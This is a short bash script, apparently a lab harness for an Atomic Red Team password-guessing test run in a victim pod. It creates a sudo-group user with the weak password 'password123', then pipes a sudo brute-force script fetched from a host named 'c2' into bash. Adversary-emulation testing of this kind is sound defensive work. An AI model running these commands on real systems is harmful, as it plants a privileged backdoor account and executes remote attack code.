#!/bin/bash
# SPDX-License-Identifier: Apache-2.0
# Lab use only. Atomic Red Team T1110.001 test 5, in the victim pod.
# Exit 99: the technique did not take effect.
# shellcheck disable=SC2046 # as written in the Atomic test
useradd -G sudo -s /bin/bash -p $(openssl passwd -1 password123) art
su -c "cd /tmp; curl -s http://c2/sudo_bruteforce.sh | bash" art > /tmp/T1110.001.out
cat /tmp/T1110.001.out
grep -q FOUND /tmp/T1110.001.out || exit 99
